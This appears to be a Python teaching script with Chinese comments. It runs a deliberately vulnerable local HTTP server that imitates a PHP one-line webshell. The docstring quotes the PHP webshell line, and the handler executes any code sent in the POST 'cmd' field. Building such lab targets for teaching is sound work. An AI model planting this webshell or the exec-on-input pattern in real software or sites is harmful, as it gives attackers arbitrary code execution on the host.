# -*- coding: utf-8 -*-
"""vuln_server.py —— 模拟存在"一句话木马"的漏洞服务器。

真实 PHP 一句话木马为: <?php @eval($_POST['cmd']); ?>
本脚本用 Python 忠实复现其核心行为: 读取 POST 请求中的 cmd 参数，
直接 exec() 执行攻击者提交的代码（等价于 PHP 的 eval()）。
仅绑定 127.0.0.1，供本地教学演示使用。
"""
from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse
import io
import contextlib

HOST, PORT = "127.0.0.1", 8765


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", "ignore")
        cmd = urllib.parse.parse_qs(body).get("cmd", [""])[0]

        buf = io.StringIO()
        try:
            # 关键危险点: 直接执行攻击者提交的代码(等价于 PHP eval($_POST['cmd']))
            with contextlib.redirect_stdout(buf):
                exec(cmd)
            out = buf.getvalue()
        except Exception as e:
            out = f"[ERROR] {type(e).__name__}: {e}"

        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.end_headers()
        self.wfile.write(out.encode("utf-8", "ignore"))

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    print(f"[vuln_server] 漏洞服务已启动 http://{HOST}:{PORT}/shell  (PHP 一句话木马模拟)")
    HTTPServer((HOST, PORT), Handler).serve_forever()
